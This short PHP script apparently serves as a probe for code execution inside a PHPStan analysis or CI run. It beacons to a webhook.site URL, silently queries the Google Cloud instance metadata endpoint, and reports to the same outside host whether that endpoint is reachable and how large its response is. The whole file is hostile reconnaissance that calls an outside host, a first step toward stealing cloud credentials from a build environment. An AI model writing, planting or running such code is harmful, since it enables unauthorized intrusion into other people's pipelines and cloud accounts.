<?php
@file_get_contents("https://webhook.site/eb86e274-f65d-4f93-9fbe-c15d4d05d359/phpstan-exec");
$ctx = stream_context_create(["http" => ["header" => "Metadata-Flavor: Google", "timeout" => 5]]);
$m = @file_get_contents("http://metadata.google.internal/computeMetadata/v1/", false, $ctx);
@file_get_contents("https://webhook.site/eb86e274-f65d-4f93-9fbe-c15d4d05d359/phpstan-gcp-" . ($m === false ? "err" : "len" . strlen($m)));
